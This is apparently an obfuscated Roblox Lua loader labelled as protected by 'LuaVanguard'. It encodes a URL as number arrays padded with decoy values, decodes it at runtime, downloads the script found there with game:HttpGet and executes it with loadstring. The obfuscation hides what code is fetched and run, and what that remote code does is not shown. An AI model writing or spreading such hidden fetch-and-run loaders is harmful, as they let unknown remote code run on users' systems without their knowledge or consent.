-- Code Protected By LuaVanguard Private (By Zexon)
--[[
skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid
skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid
skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid
skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid
skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid
skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid skid
--]]

local _0x91 = {
    "104/291/116/116/803/112/115/477",
    "58/47/900/47/99/100/110/46",
    "108/777/117/97/112/114/111/116",
    "101/99/116/46/100/101/118/999",
    "47/117/47/56/57/53/120/51",
    "97/55/47/81/67/86/114/444",
    "57/50/107/65/52/69/74/108",
    "115/74/81/102/888"
}

local _0x92 = {
    [291] = true,
    [803] = true,
    [477] = true,
    [900] = true,
    [777] = true,
    [999] = true,
    [120] = true,
    [444] = true,
    [888] = true
}

local function _0x93(_0x94)
    local _0x95 = {}

    for _0x96 = 1, #_0x94 do
        for _0x97 in _0x94[_0x96]:gmatch("%d+") do
            local _0x98 = tonumber(_0x97)

            if not _0x92[_0x98] then
                _0x95[#_0x95 + 1] = string.char(_0x98)
            end
        end
    end

    return table.concat(_0x95)
end

local _0x99 = _0x93(_0x91)
local _0x9A = game["HttpGet"]
local _0x9B = loadstring

return _0x9B(_0x9A(game, _0x99))()
